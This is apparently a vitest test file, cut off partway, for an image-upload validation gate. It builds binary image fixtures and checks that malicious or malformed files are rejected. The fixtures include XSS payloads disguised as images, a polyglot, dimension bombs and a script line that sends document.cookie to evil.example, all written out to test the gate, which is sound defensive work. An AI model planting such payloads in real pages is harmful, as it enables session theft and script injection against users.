import { describe, it, expect } from 'vitest';
import { deflateRawSync } from '../zipBuilder';
import {
  DEFAULT_CLOUD_SAFE_MAX_BYTES,
  DEFAULT_MAX_INTAKE_IMAGE_BYTES,
  MediaIntakeError,
  decodeValidatedImageToCanvas,
  detectCanvasAlphaFast,
  encodeCanvasToCloudSafeBlob,
  mediaErrorToTranslationKey,
  prepareValidatedStudioImage,
  sniffAndValidateImageHeader,
} from '../mediaIntakeGate';
import {
  hasForbiddenMarkupSignature,
  sniffCanonicalMediaMime,
} from '../canonicalMediaMime';

// ============================================================================
// REAL BINARY IMAGE & PAYLOAD BUILDERS (ZERO TAME MOCKS — PURE BYTE ARRAYS)
// ============================================================================

const CRC32_TABLE = (() => {
  const table = new Uint32Array(256);
  for (let i = 0; i < 256; i++) {
    let c = i;
    for (let k = 0; k < 8; k++) {
      c = c & 1 ? 0xedb88320 ^ (c >>> 1) : c >>> 1;
    }
    table[i] = c >>> 0;
  }
  return table;
})();

function crc32(bytes: Uint8Array): number {
  let c = 0xffffffff;
  for (let i = 0; i < bytes.byteLength; i++) {
    c = CRC32_TABLE[(c ^ bytes[i]) & 0xff] ^ (c >>> 8);
  }
  return (c ^ 0xffffffff) >>> 0;
}

function adler32(bytes: Uint8Array): number {
  let s1 = 1;
  let s2 = 0;
  for (let i = 0; i < bytes.byteLength; i++) {
    s1 = (s1 + bytes[i]) % 65521;
    s2 = (s2 + s1) % 65521;
  }
  return ((s2 << 16) | s1) >>> 0;
}

function zlibCompressSync(raw: Uint8Array): Uint8Array {
  const deflated = deflateRawSync(raw);
  const out = new Uint8Array(2 + deflated.byteLength + 4);
  out[0] = 0x78;
  out[1] = 0x9c;
  out.set(deflated, 2);
  writeU32BE(out, 2 + deflated.byteLength, adler32(raw));
  return out;
}

function writeU32BE(out: Uint8Array, offset: number, val: number): void {
  out[offset] = (val >>> 24) & 0xff;
  out[offset + 1] = (val >>> 16) & 0xff;
  out[offset + 2] = (val >>> 8) & 0xff;
  out[offset + 3] = val & 0xff;
}

function writeU16BE(out: Uint8Array, offset: number, val: number): void {
  out[offset] = (val >>> 8) & 0xff;
  out[offset + 1] = val & 0xff;
}

function writeU32LE(out: Uint8Array, offset: number, val: number): void {
  out[offset] = val & 0xff;
  out[offset + 1] = (val >>> 8) & 0xff;
  out[offset + 2] = (v_shift(val, 16)) & 0xff;
  out[offset + 3] = (v_shift(val, 24)) & 0xff;
}

function v_shift(v: number, bits: number): number {
  return v >>> bits;
}

function concatBytes(...chunks: Uint8Array[]): Uint8Array {
  const total = chunks.reduce((acc, c) => acc + c.byteLength, 0);
  const out = new Uint8Array(total);
  let pos = 0;
  for (const c of chunks) {
    out.set(c, pos);
    pos += c.byteLength;
  }
  return out;
}

function makePngChunk(typeAscii: string, data: Uint8Array): Uint8Array {
  const chunk = new Uint8Array(12 + data.byteLength);
  writeU32BE(chunk, 0, data.byteLength);
  for (let i = 0; i < 4; i++) {
    chunk[4 + i] = typeAscii.charCodeAt(i) & 0xff;
  }
  chunk.set(data, 8);
  const crc = crc32(chunk.subarray(4, 8 + data.byteLength));
  writeU32BE(chunk, 8 + data.byteLength, crc);
  return chunk;
}

const PNG_SIG = new Uint8Array([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]);

function buildRealValidPngBytes(opts: {
  width: number;
  height: number;
  colorType?: number; // 6 = RGBA, 2 = RGB
  extraChunksBeforeIdat?: Uint8Array[];
  alphaByte?: number;
}): Uint8Array {
  const colorType = opts.colorType ?? 6;
  const channels = colorType === 6 ? 4 : 3;
  const ihdr = new Uint8Array(13);
  writeU32BE(ihdr, 0, opts.width);
  writeU32BE(ihdr, 4, opts.height);
  ihdr[8] = 8;
  ihdr[9] = colorType;
  ihdr[10] = 0;
  ihdr[11] = 0;
  ihdr[12] = 0;

  const stride = 1 + opts.width * channels;
  const rawScanlines = new Uint8Array(opts.height * stride);
  const alphaVal = opts.alphaByte ?? 128;
  for (let y = 0; y < opts.height; y++) {
    const rowOff = y * stride;
    rawScanlines[rowOff] = 0;
    for (let x = 0; x < opts.width; x++) {
      const px = rowOff + 1 + x * channels;
      rawScanlines[px] = (x * 17 + y * 31) & 0xff;
      rawScanlines[px + 1] = (x * 43 + 90) & 0xff;
      rawScanlines[px + 2] = (y * 29 + 140) & 0xff;
      if (channels === 4) {
        rawScanlines[px + 3] = x === 0 && y === 0 ? 0 : alphaVal;
      }
    }
  }

  const compressedIdat = zlibCompressSync(rawScanlines);
  return concatBytes(
    PNG_SIG,
    makePngChunk('IHDR', ihdr),
    ...(opts.extraChunksBeforeIdat ?? []),
    makePngChunk('IDAT', compressedIdat),
    makePngChunk('IEND', new Uint8Array(0))
  );
}

function buildFakeDimensionPngHeader(width: number, height: number, colorType = 6): Uint8Array {
  const ihdr = new Uint8Array(13);
  writeU32BE(ihdr, 0, width);
  writeU32BE(ihdr, 4, height);
  ihdr[8] = 8;
  ihdr[9] = colorType;
  return concatBytes(
    PNG_SIG,
    makePngChunk('IHDR', ihdr),
    makePngChunk('IDAT', new Uint8Array([0x78, 0x9c, 0x63, 0x00, 0x00, 0x00, 0x01, 0x00, 0x01])),
    makePngChunk('IEND', new Uint8Array(0))
  );
}

function buildJpegBytes(opts: {
  width: number;
  height: number;
  sofMarker?: number; // 0xC0 = SOF0, 0xC2 = SOF2
  app1Payload?: Uint8Array;
  omitSof?: boolean;
}): Uint8Array {
  const parts: Uint8Array[] = [new Uint8Array([0xff, 0xd8])];

  const jfif = new Uint8Array([
    0xff, 0xe0, 0x00, 0x10, 0x4a, 0x46, 0x49, 0x46, 0x00, 0x01, 0x01, 0x01, 0x00, 0x48, 0x00,
    0x48, 0x00, 0x00,
  ]);
  parts.push(jfif);

  if (opts.app1Payload) {
    const segLen = 2 + opts.app1Payload.byteLength;
    const app1 = new Uint8Array(2 + segLen);
    app1[0] = 0xff;
    app1[1] = 0xe1;
    writeU16BE(app1, 2, segLen);
    app1.set(opts.app1Payload, 4);
    parts.push(app1);
  }

  if (!opts.omitSof) {
    const sof = new Uint8Array(19);
    sof[0] = 0xff;
    sof[1] = opts.sofMarker ?? 0xc0;
    writeU16BE(sof, 2, 17);
    sof[4] = 8;
    writeU16BE(sof, 5, opts.height);
    writeU16BE(sof, 7, opts.width);
    sof[9] = 3;
    sof[10] = 1;
    sof[11] = 0x22;
    sof[12] = 0;
    sof[13] = 2;
    sof[14] = 0x11;
    sof[15] = 1;
    sof[16] = 3;
    sof[17] = 0x11;
    sof[18] = 1;
    parts.push(sof);
  }

  parts.push(
    new Uint8Array([
      0xff, 0xda, 0x00, 0x0c, 0x03, 0x01, 0x00, 0x02, 0x11, 0x03, 0x11, 0x00, 0x3f, 0x00, 0x7f,
      0xff, 0xd9,
    ])
  );
  return concatBytes(...parts);
}

function buildWebpVp8xBytes(width: number, height: number, hasAlpha = true): Uint8Array {
  const out = new Uint8Array(30);
  out.set(new TextEncoder().encode('RIFF'), 0);
  writeU32LE(out, 4, 22);
  out.set(new TextEncoder().encode('WEBP'), 8);
  out.set(new TextEncoder().encode('VP8X'), 12);
  writeU32LE(out, 16, 10);
  out[20] = hasAlpha ? 0x10 : 0x00;
  const wm1 = Math.max(0, width - 1);
  const hm1 = Math.max(0, height - 1);
  out[24] = wm1 & 0xff;
  out[25] = (wm1 >>> 8) & 0xff;
  out[26] = (wm1 >>> 16) & 0xff;
  out[27] = hm1 & 0xff;
  out[28] = (hm1 >>> 8) & 0xff;
  out[29] = (hm1 >>> 16) & 0xff;
  return out;
}

function buildWebpVp8lBytes(width: number, height: number, hasAlpha = true): Uint8Array {
  // RIFF (4) + size (4) + WEBP (4) + VP8L (4) + size=8 (4) + 0x2F (1) + packed_bits (4) + pad (3) = 28B
  const out = new Uint8Array(28);
  out.set(new TextEncoder().encode('RIFF'), 0);
  writeU32LE(out, 4, 20);
  out.set(new TextEncoder().encode('WEBP'), 8);
  out.set(new TextEncoder().encode('VP8L'), 12);
  writeU32LE(out, 16, 8);
  out[20] = 0x2f;
  const wm1 = (Math.max(1, width) - 1) & 0x3fff;
  const hm1 = (Math.max(1, height) - 1) & 0x3fff;
  const alphaBit = hasAlpha ? 1 : 0;
  const bits = (wm1 | (hm1 << 14) | (alphaBit << 28)) >>> 0;
  writeU32LE(out, 21, bits);
  return out;
}

function buildIsoBmffFtypBytes(majorBrand4: string, compatBrands: string[] = []): Uint8Array {
  const boxSize = 16 + compatBrands.length * 4;
  const out = new Uint8Array(boxSize + 16);
  writeU32BE(out, 0, boxSize);
  out.set(new TextEncoder().encode('ftyp'), 4);
  out.set(new TextEncoder().encode(majorBrand4.padEnd(4, ' ').slice(0, 4)), 8);
  writeU32BE(out, 12, 0);
  compatBrands.forEach((b, idx) => {
    out.set(new TextEncoder().encode(b.padEnd(4, ' ').slice(0, 4)), 16 + idx * 4);
  });
  writeU32BE(out, boxSize, 16);
  out.set(new TextEncoder().encode('mdat'), boxSize + 4);
  return out;
}

function toArrayBuffer(u8: Uint8Array): ArrayBuffer {
  const copy = new Uint8Array(u8.byteLength);
  copy.set(u8);
  return copy.buffer;
}

function makeBlob(u8: Uint8Array, mime = 'image/png'): Blob {
  return new Blob([toArrayBuffer(u8)], { type: mime });
}

// ============================================================================
// SUITE 1: >= 25 REAL BINARY FIXTURES AGAINST MEDIA INTAKE GATE
// ============================================================================

describe('F2-06 Media Intake Gate — 28 Real Binary Byte Fixtures & Adversarial Bombs', () => {
  interface NegativeFixture {
    id: string;
    blob: Blob;
    expectedCode: string;
    expectedI18nKey: string;
    maxElapsedMs?: number;
    requiresDecodeStep?: boolean;
  }

  const xssSvgBytes = new TextEncoder().encode(
    '<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"><circle r="10"/></svg>'
  );
  const utf8BomHtmlBytes = concatBytes(
    new Uint8Array([0xef, 0xbb, 0xbf]),
    new TextEncoder().encode('<!DOCTYPE html><html><body onload="alert(1)">xss</body></html>')
  );
  const utf16LeSvgBytes = (() => {
    const ascii = '<svg onload="alert(1)"></svg>';
    const buf = new Uint8Array(2 + ascii.length * 2);
    buf[0] = 0xff;
    buf[1] = 0xfe;
    for (let i = 0; i < ascii.length; i++) {
      buf[2 + i * 2] = ascii.charCodeAt(i);
      buf[2 + i * 2 + 1] = 0x00;
    }
    return buf;
  })();
  const xmlForeignObjectBytes = new TextEncoder().encode(
    '   \r\n<?xml version="1.0"?><svg><foreignObject><iframe src="javascript:alert(1)"/></foreignObject></svg>'
  );
  const rawScriptDisguisedBytes = new TextEncoder().encode(
    '<script>fetch("https://evil.example/steal?c="+document.cookie)</script>'
  );
  // HTML+PNG polyglot starting with `<iframe` followed by raw PNG signature
  const htmlPngPolyglotBytes = concatBytes(
    new TextEncoder().encode('<iframe src="javascript:alert(1)"></iframe>'),
    PNG_SIG
  );
  const gzipSvgzBombBytes = new Uint8Array([
    0x1f, 0x8b, 0x08, 0x00, 0x00, 0x00, 0x00, 0x00, 0x02, 0x03, 0xed, 0xc1, 0x01, 0x0d, 0x00,
    0x00,
  ]);
  const webmVideoBytes = concatBytes(
    new Uint8Array([0x1a, 0x45, 0xdf, 0xa3, 0x9f, 0x42, 0x86, 0x81, 0x01, 0x42, 0x82, 0x84]),
    new TextEncoder().encode('webmV_VP9')
  );
  const mp4VideoBytes = concatBytes(
    buildIsoBmffFtypBytes('isom', ['isom', 'iso2', 'avc1', 'mp41']),
    new TextEncoder().encode('videavc1')
  );
  // Legacy GIF89a (not part of the 10-MIME canonical studio vault whitelist -> UNSUPPORTED_FORMAT)
  const gif89aDisguisedAsPng = new Uint8Array([
    0x47, 0x49, 0x46, 0x38, 0x39, 0x61, 0x10, 0x00, 0x10, 0x00, 0x80, 0x00, 0x00, 0x3b,
  ]);

  const oversized25MbBlob = (() => {
    const b = makeBlob(buildFakeDimensionPngHeader(32, 32), 'image/png');
    Object.defineProperty(b, 'size', { value: DEFAULT_MAX_INTAKE_IMAGE_BYTES + 1 });
    return b;
  })();

  const corruptPngMissingIdatBytes = concatBytes(
    PNG_SIG,
    makePngChunk(
      'IHDR',
      (() => {
        const d = new Uint8Array(13);
        writeU32BE(d, 0, 16);
        writeU32BE(d, 4, 16);
        d[8] = 8;
        d[9] = 6;
        return d;
      })()
    ),
    new Uint8Array([0x00, 0x00, 0x00, 0x20, 0x49, 0x44, 0x41, 0x54, 0xde, 0xad])
  );

  const truncatedWebpBytes = (() => {
    const out = new Uint8Array(20);
    out.set(new TextEncoder().encode('RIFF'), 0);
    writeU32LE(out, 4, 12);
    out.set(new TextEncoder().encode('WEBP'), 8);
    out.set(new TextEncoder().encode('VP8X'), 12);
    writeU32LE(out, 16, 10);
    return out;
  })();

  const negativeFixtures: NegativeFixture[] = [
    {
      id: '01: 0 B empty file',
      blob: makeBlob(new Uint8Array(0), 'image/png'),
      expectedCode: 'EMPTY_FILE',
      expectedI18nKey: 'intakeErrEmptyFile',
    },
    {
      id: '02: 7 B truncated PNG signature',
      blob: makeBlob(new Uint8Array([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a]), 'image/png'),
      expectedCode: 'UNSUPPORTED_FORMAT',
      expectedI18nKey: 'intakeErrUnsupportedFormat',
    },
    {
      id: '03: 20000x20000 (400 MP) fake IHDR PNG decompression bomb (<15ms header gate)',
      blob: makeBlob(buildFakeDimensionPngHeader(20_000, 20_000), 'image/png'),
      expectedCode: 'DIMENSIONS_EXCEEDED',
      expectedI18nKey: 'intakeErrDimensionsExceeded',
      maxElapsedMs: 25,
    },
    {
      id: '04: 9000x64 (>8192px single-axis) PNG IHDR bomb',
      blob: makeBlob(buildFakeDimensionPngHeader(9_000, 64), 'image/png'),
      expectedCode: 'DIMENSIONS_EXCEEDED',
      expectedI18nKey: 'intakeErrDimensionsExceeded',
    },
    {
      id: '05: 0x0 zero-dimension PNG IHDR',
      blob: makeBlob(buildFakeDimensionPngHeader(0, 0), 'image/png'),
      expectedCode: 'CORRUPT_DECODE',
      expectedI18nKey: 'intakeErrCorruptDecode',
    },
    {
      id: '06: 12000x12000 (144 MP) JPEG SOF0 dimension bomb',
      blob: makeBlob(
        buildJpegBytes({ width: 12_000, height: 12_000, sofMarker: 0xc0 }),
        'image/jpeg'
      ),
      expectedCode: 'DIMENSIONS_EXCEEDED',
      expectedI18nKey: 'intakeErrDimensionsExceeded',
      maxElapsedMs: 25,
    },
    {
      id: '07: 10000x10000 (100 MP) Progressive JPEG SOF2 dimension bomb',
      blob: makeBlob(
        buildJpegBytes({ width: 10_000, height: 10_000, sofMarker: 0xc2 }),
        'image/jpeg'
      ),
      expectedCode: 'DIMENSIONS_EXCEEDED',
      expectedI18nKey: 'intakeErrDimensionsExceeded',
    },
    {
      id: '08: .png-disguised <svg onload="alert(1)"> XSS payload',
      blob: makeBlob(xssSvgBytes, 'image/png'),
      expectedCode: 'UNSAFE_MARKUP',
      expectedI18nKey: 'intakeErrUnsafeMarkup',
    },
    {
      id: '09: UTF-8 BOM + <!DOCTYPE html> XSS payload disguised as image/jpeg',
      blob: makeBlob(utf8BomHtmlBytes, 'image/jpeg'),
      expectedCode: 'UNSAFE_MARKUP',
      expectedI18nKey: 'intakeErrUnsafeMarkup',
    },
    {
      id: '10: UTF-16LE BOM + <svg onload="alert(1)"> wide-char XSS payload',
      blob: makeBlob(utf16LeSvgBytes, 'image/png'),
      expectedCode: 'UNSAFE_MARKUP',
      expectedI18nKey: 'intakeErrUnsafeMarkup',
    },
    {
      id: '11: Leading whitespace + <?xml?><svg><foreignObject><iframe> XSS payload',
      blob: makeBlob(xmlForeignObjectBytes, 'image/webp'),
      expectedCode: 'UNSAFE_MARKUP',
      expectedI18nKey: 'intakeErrUnsafeMarkup',
    },
    {
      id: '12: Raw <script> payload disguised as image/png',
      blob: makeBlob(rawScriptDisguisedBytes, 'image/png'),
      expectedCode: 'UNSAFE_MARKUP',
      expectedI18nKey: 'intakeErrUnsafeMarkup',
    },
    {
      id: '13: <iframe>+PNG polyglot payload disguised as image/png',
      blob: makeBlob(htmlPngPolyglotBytes, 'image/png'),
      expectedCode: 'UNSAFE_MARKUP',
      expectedI18nKey: 'intakeErrUnsafeMarkup',
    },
    {
      id: '14: GZIP 0x1f 0x8b (.svgz / gzip bomb) disguised as image/png',
      blob: makeBlob(gzipSvgzBombBytes, 'image/png'),
      expectedCode: 'UNSAFE_MARKUP',
      expectedI18nKey: 'intakeErrUnsafeMarkup',
    },
    {
      id: '15: ISO-BMFF ftypheic (HEIC container)',
      blob: makeBlob(buildIsoBmffFtypBytes('heic', ['mif1', 'heic']), 'image/heic'),
      expectedCode: 'UNSUPPORTED_BRAND',
      expectedI18nKey: 'intakeErrUnsupportedBrand',
    },
    {
      id: '16: ISO-BMFF ftypheix (HEIX container disguised as image/jpeg)',
      blob: makeBlob(buildIsoBmffFtypBytes('heix', ['heix']), 'image/jpeg'),
      expectedCode: 'UNSUPPORTED_BRAND',
      expectedI18nKey: 'intakeErrUnsupportedBrand',
    },
    {
      id: '17: ISO-BMFF ftypavif (AVIF container)',
      blob: makeBlob(buildIsoBmffFtypBytes('avif', ['mif1', 'avif']), 'image/avif'),
      expectedCode: 'UNSUPPORTED_BRAND',
      expectedI18nKey: 'intakeErrUnsupportedBrand',
    },
    {
      id: '18: ISO-BMFF ftypmif1 (HEIF MIF1 brand)',
      blob: makeBlob(buildIsoBmffFtypBytes('mif1', ['mif1']), 'image/png'),
      expectedCode: 'UNSUPPORTED_BRAND',
      expectedI18nKey: 'intakeErrUnsupportedBrand',
    },
    {
      id: '19: ISO-BMFF ftypqt   (QuickTime .mov container)',
      blob: makeBlob(buildIsoBmffFtypBytes('qt  ', ['qt  ']), 'video/quicktime'),
      expectedCode: 'UNSUPPORTED_BRAND',
      expectedI18nKey: 'intakeErrUnsupportedBrand',
    },
    {
      id: '20: video/mp4 (ftypisom + avc1) rejected at visual/vault image intake gate',
      blob: makeBlob(mp4VideoBytes, 'video/mp4'),
      expectedCode: 'UNSUPPORTED_FORMAT',
      expectedI18nKey: 'intakeErrUnsupportedFormat',
    },
    {
      id: '21: video/webm (EBML + V_VP9) rejected at visual/vault image intake gate',
      blob: makeBlob(webmVideoBytes, 'video/webm'),
      expectedCode: 'UNSUPPORTED_FORMAT',
      expectedI18nKey: 'intakeErrUnsupportedFormat',
    },
    {
      id: '22: >25 MB oversized raster payload rejected in O(1) preflight',
      blob: oversized25MbBlob,
      expectedCode: 'FILE_TOO_LARGE',
      expectedI18nKey: 'intakeErrFileTooLarge',
      maxElapsedMs: 25,
    },
    {
      id: '23: Truncated WebP VP8X header rejected with CORRUPT_DECODE',
      blob: makeBlob(truncatedWebpBytes, 'image/webp'),
      expectedCode: 'CORRUPT_DECODE',
      expectedI18nKey: 'intakeErrCorruptDecode',
    },
    {
      id: '24: 16384x16384 (268 MP) WebP VP8X dimension bomb',
      blob: makeBlob(buildWebpVp8xBytes(16_384, 16_384, true), 'image/webp'),
      expectedCode: 'DIMENSIONS_EXCEEDED',
      expectedI18nKey: 'intakeErrDimensionsExceeded',
    },
    {
      id: '25: 10000x10000 (100 MP) WebP VP8L lossless dimension bomb',
      blob: makeBlob(buildWebpVp8lBytes(10_000, 10_000, true), 'image/webp'),
      expectedCode: 'DIMENSIONS_EXCEEDED',
      expectedI18nKey: 'intakeErrDimensionsExceeded',
    },
    {
      id: '26: Corrupt PNG missing IDAT/IEND framing rejected at decode stage',
      blob: makeBlob(corruptPngMissingIdatBytes, 'image/png'),
      expectedCode: 'CORRUPT_DECODE',
      expectedI18nKey: 'intakeErrCorruptDecode',
      requiresDecodeStep: true,
    },
    {
      id: '27: Truncated JPEG missing SOF marker before EOI rejected with CORRUPT_DECODE',
      blob: makeBlob(buildJpegBytes({ width: 64, height: 64, omitSof: true }), 'image/jpeg'),
      expectedCode: 'CORRUPT_DECODE',
      expectedI18nKey: 'intakeErrCorruptDecode',
    },
    {
      id: '28: Non-canonical GIF89a disguised as image/png rejected by 10-MIME whitelist',
      blob: makeBlob(gif89aDisguisedAsPng, 'image/png'),
      expectedCode: 'UNSUPPORTED_FORMAT',
      expectedI18nKey: 'intakeErrUnsupportedFormat',
    },
  ];

  it('maintains >= 25 distinct real binary fixtures in the adversarial corpus', () => {
    expect(negativeFixtures.length).toBeGreaterThanOrEqual(25);
  });

  for (const fx of negativeFixtures) {
    it(`rejects fixture [${fx.id}] with ${fx.expectedCode} (${fx.expectedI18nKey})`, async () => {
      const t0 = performance.now();
      let caught: unknown = null;
      try {
        if (fx.requiresDecodeStep) {
          await decodeValidatedImageToCanvas(fx.blob);
        } else {
          await sniffAndValidateImageHeader(fx.blob);
        }
      } catch (err) {
        caught = err;
      }
      const elapsedMs = performance.now() - t0;

      expect(caught).toBeInstanceOf(MediaIntakeError);
      const mediaErr = caught as MediaIntakeError;
      expect(mediaErr.code).toBe(fx.expectedCode);
      expect(mediaErr.translationKey).toBe(fx.expectedI18nKey);
      expect(mediaErrorToTranslationKey(mediaErr)).toBe(fx.expectedI18nKey);

      if (fx.maxElapsedMs !== undefined) {
        expect(elapsedMs).toBeLessThan(fx.maxElapsedMs);
      }
    });
  }

  it('accepts valid canonical studio raster formats: RGBA PNG, alpha WebP VP8X, and lossless WebP VP8L', async () => {
    const validPng = makeBlob(
      buildRealValidPngBytes({ width: 24, height: 18, colorType: 6 }),
      'image/png'
    );
    const validWebpVp8x = makeBlob(buildWebpVp8xBytes(32, 24, true), 'image/webp');
    const validWebpVp8l = makeBlob(buildWebpVp8lBytes(20, 16, false), 'image/webp');

    const pngInfo = await sniffAndValidateImageHeader(validPng);
    expect(pngInfo.mime).toBe('image/png');
    expect(pngInfo.width).toBe(24);
    expect(pngInfo.height).toBe(18);
    expect(pngInfo.hasAlpha).toBe(true);

    const webpInfo = await sniffAndValidateImageHeader(validWebpVp8x);
    expect(webpInfo.mime).toBe('image/webp');
    expect(webpInfo.width).toBe(32);
    expect(webpInfo.height).toBe(24);
    expect(webpInfo.hasAlpha).toBe(true);

    const webpLosslessInfo = await sniffAndValidateImageHeader(validWebpVp8l);
    expect(webpLosslessInfo.mime).toBe('image/webp');
    expect(webpLosslessInfo.width).toBe(20);
    expect(webpLosslessInfo.height).toBe(16);
    expect(webpLosslessInfo.hasAlpha).toBe(false);
  });
});

// ============================================================================
// SUITE 2: CRITICAL POSITIVE XMP PRESERVATION (`VETO-S2-07`)
// ============================================================================

describe('F2-06 VETO-S2-07 — Valid JPEG & PNG with Embedded Adobe Photoshop XMP XML Must Be Accepted', () => {
  const adobeXmpPacket =
    '<?xpacket begin="\uFEFF" id="W5M0MpCehiHzreSzNTczkc9d"?>' +
    '<x:xmpmeta xmlns:x="adobe:ns:meta/" x:xmptk="Adobe XMP Core 7.1-c000">' +
    '<rdf:RDF xmlns:rdf="http://www.w3.org/1999/02/22-rdf-syntax-ns#">' +
    '<rdf:Description rdf:about="" xmlns:xmp="http://ns.adobe.com/xap/1.0/" xmp:CreatorTool="Adobe Photoshop 25.0"/>' +
    '</rdf:RDF></x:xmpmeta>' +
    '<?xpacket end="w"?>';

  it('accepts a real JPEG (FF D8 FF E1 ...) containing an Adobe Photoshop XMP XML packet across all gates', async () => {
    const xmpApp1Payload = concatBytes(
      new TextEncoder().encode('http://ns.adobe.com/xap/1.0/\0'),
      new TextEncoder().encode(adobeXmpPacket)
    );
    const jpegWithXmpBytes = buildJpegBytes({
      width: 64,
      height: 48,
      sofMarker: 0xc0,
      app1Payload: xmpApp1Payload,
    });

    const asciiPreview = new TextDecoder().decode(jpegWithXmpBytes);
    expect(asciiPreview).toContain('<?xpacket');
    expect(asciiPreview).toContain('<x:xmpmeta');
    expect(asciiPreview).toContain('<rdf:Description');

    expect(hasForbiddenMarkupSignature(jpegWithXmpBytes)).toBe(false);

    const sniff = sniffCanonicalMediaMime(jpegWithXmpBytes, 'image/jpeg');
    expect(sniff.ok).toBe(true);
    if (sniff.ok) {
      expect(sniff.mime).toBe('image/jpeg');
    }

    const jpegBlob = makeBlob(jpegWithXmpBytes, 'image/jpeg');
    const header = await sniffAndValidateImageHeader(jpegBlob);
    expect(header.mime).toBe('image/jpeg');
    expect(header.width).toBe(64);
    expect(header.height).toBe(48);
    expect(header.hasAlpha).toBe(false);

    const decoded = await decodeValidatedImageToCanvas(jpegBlob);
    expect(decoded.width).toBe(64);
    expect(decoded.height).toBe(48);

    const prepared = await prepareValidatedStudioImage(jpegBlob);
    expect(prepared.mime).toBe('image/jpeg');
    expect(prepared.blob.size).toBeGreaterThan(0);
    expect(prepared.blob.size).toBeLessThanOrEqual(DEFAULT_CLOUD_SAFE_MAX_BYTES);
  });

  it('accepts a real RGBA PNG containing an iTXt XML:com.adobe.xmp Adobe Photoshop block across all gates', async () => {
    const itxtData = concatBytes(
      new TextEncoder().encode('XML:com.adobe.xmp\0\0\0\0\0'),
      new TextEncoder().encode(adobeXmpPacket)
    );
    const pngWithXmpBytes = buildRealValidPngBytes({
      width: 32,
      height: 32,
      colorType: 6,
      extraChunksBeforeIdat: [makePngChunk('iTXt', itxtData)],
    });

    const asciiPreview = new TextDecoder('utf-8', { fatal: false }).decode(pngWithXmpBytes);
    expect(asciiPreview).toContain('<?xpacket');
    expect(asciiPreview).toContain('<x:xmpmeta');

    expect(hasForbiddenMarkupSignature(pngWithXmpBytes)).toBe(false);

    const sniff = sniffCanonicalMediaMime(pngWithXmpBytes, 'image/png');
    expect(sniff.ok).toBe(true);
    if (sniff.ok) {
      expect(sniff.mime).toBe('image/png');
    }

    const pngBlob = makeBlob(pngWithXmpBytes, 'image/png');
    const header = await sniffAndValidateImageHeader(pngBlob);
    expect(header.mime).toBe('image/png');
    expect(header.width).toBe(32);
    expect(header.height).toBe(32);
    expect(header.hasAlpha).toBe(true);

    const prepared = await prepareValidatedStudioImage(pngBlob);
    expect(prepared.mime).toBe('image/png');
    expect(prepared.encodedMime).not.toBe('image/jpeg');
    expect(prepared.blob.size).toBeLessThanOrEqual(DEFAULT_CLOUD_SAFE_MAX_BYTES);
  });
});

// ============================================================================
// SUITE 3: ALPHA DETECTION & CLOUD-SAFE ENCODING (`VETO-S2-07`, `VETO-S3-12`)
// ============================================================================

describe('F2-06 VETO-S2-07 & VETO-S3-12 — detectCanvasAlphaFast & Alpha-Preserving <= 3.8 MB Cloud Encoding', () => {
  it('accurately distinguishes opaque, transparent-cutout, watercolor-translucent, and headerHasAlpha=false inputs via 64x64 probe downsampling without touching caller GPU context', () => {
    const prevDocument = (globalThis as { document?: unknown }).document;
    let callerWillReadFrequentlyCalled = false;

    interface RgbaSurface {
      width: number;
      height: number;
      rgba: Uint8ClampedArray;
      isCallerScene?: boolean;
      getContext: (kind: string, opts?: { willReadFrequently?: boolean }) => unknown;
    }

    function createRgbaSurface(
      initW: number,
      initH: number,
      fillPixel?: (x: number, y: number) => [number, number, number, number],
      isCallerScene = false
    ): RgbaSurface {
      let w = initW;
      let h = initH;
      let rgba = new Uint8ClampedArray(Math.max(1, w * h) * 4);
      if (fillPixel && w > 0 && h > 0) {
        for (let y = 0; y < h; y++) {
          for (let x = 0; x < w; x++) {
            const [r, g, b, a] = fillPixel(x, y);
            const i = (y * w + x) * 4;
            rgba[i] = r;
            rgba[i + 1] = g;
            rgba[i + 2] = b;
            rgba[i + 3] = a;
          }
        }
      }

      const surface: RgbaSurface = {
        get width() {
          return w;
        },
        set width(nextW: number) {
          w = nextW;
          rgba = new Uint8ClampedArray(Math.max(0, w * h) * 4);
        },
        get height() {
          return h;
        },
        set height(nextH: number) {
          h = nextH;
          rgba = new Uint8ClampedArray(Math.max(0, w * h) * 4);
        },
        get rgba() {
          return rgba;
        },
        isCallerScene,
        getContext: (kind: string, opts?: { willReadFrequently?: boolean }) => {
          if (kind !== '2d') return null;
          if (isCallerScene && opts?.willReadFrequently) {
            callerWillReadFrequentlyCalled = true;
          }
          return {
            canvas: surface,
            clearRect: () => {
              rgba.fill(0);
            },
            drawImage: (src: RgbaSurface, _dx: number, _dy: number, dw: number, dh: number) => {
              if (!src?.rgba || src.width <= 0 || src.height <= 0) return;
              for (let y = 0; y < dh; y++) {
                const sy = Math.min(src.height - 1, Math.floor((y * src.height) / dh));
                for (let x = 0; x < dw; x++) {
                  const sx = Math.min(src.width - 1, Math.floor((x * src.width) / dw));
                  const sIdx = (sy * src.width + sx) * 4;
                  const dIdx = (y * w + x) * 4;
                  rgba[dIdx] = src.rgba[sIdx];
                  rgba[dIdx + 1] = src.rgba[sIdx + 1];
                  rgba[dIdx + 2] = src.rgba[sIdx + 2];
                  rgba[dIdx + 3] = src.rgba[sIdx + 3];
                }
              }
            },
            getImageData: (_sx: number, _sy: number, sw: number, sh: number) => ({
              data: rgba.subarray(0, sw * sh * 4),
              width: sw,
              height: sh,
            }),
          };
        },
      };
      return surface;
    }

    (globalThis as { document?: unknown }).document = {
      createElement: (tag: string) => {
        if (tag === 'canvas') return createRgbaSurface(1, 1);
        throw new Error(`Unexpected tag: ${tag}`);
      },
    };

    try {
      const opaqueCanvas = createRgbaSurface(
        128,
        128,
        (x, y) => [x & 0xff, y & 0xff, 120, 255],
        true
      ) as unknown as HTMLCanvasElement;
      expect(detectCanvasAlphaFast(opaqueCanvas)).toBe(false);

      const cutoutCanvas = createRgbaSurface(
        128,
        128,
        (x, y) => (x > 32 && x < 96 && y > 32 && y < 96 ? [20, 20, 20, 255] : [0, 0, 0, 0]),
        true
      ) as unknown as HTMLCanvasElement;
      expect(detectCanvasAlphaFast(cutoutCanvas)).toBe(true);

      const glazeCanvas = createRgbaSurface(
        64,
        64,
        (x, y) => (x === 32 && y === 32 ? [220, 80, 50, 180] : [255, 255, 255, 255]),
        true
      ) as unknown as HTMLCanvasElement;
      expect(detectCanvasAlphaFast(glazeCanvas)).toBe(true);

